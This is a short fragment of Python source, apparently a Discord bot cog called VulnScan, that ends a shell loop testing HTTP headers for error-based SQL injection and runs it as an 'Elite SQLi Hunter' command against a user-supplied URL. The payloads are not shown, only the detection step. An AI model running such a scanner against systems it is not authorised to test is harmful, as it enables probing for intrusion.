            f"  if echo \"$res\" | grep -qiE \"sql|mysql|postgresql|sqlite|mssql|oracle\"; then "
            f"    echo \"[!] SUCCESS: Error-based SQLi found in $header!\"; "
            f"    echo \"[+] Success: $header vulnerable\"; "
            f"  fi; "
            f"done "
        )
        
        await utils.run_smart_command(interaction, f"💉 Elite SQLi Hunter ({threads} threads): {url}", sqli_cmd)

async def setup(bot):
    await bot.add_cog(VulnScan(bot))
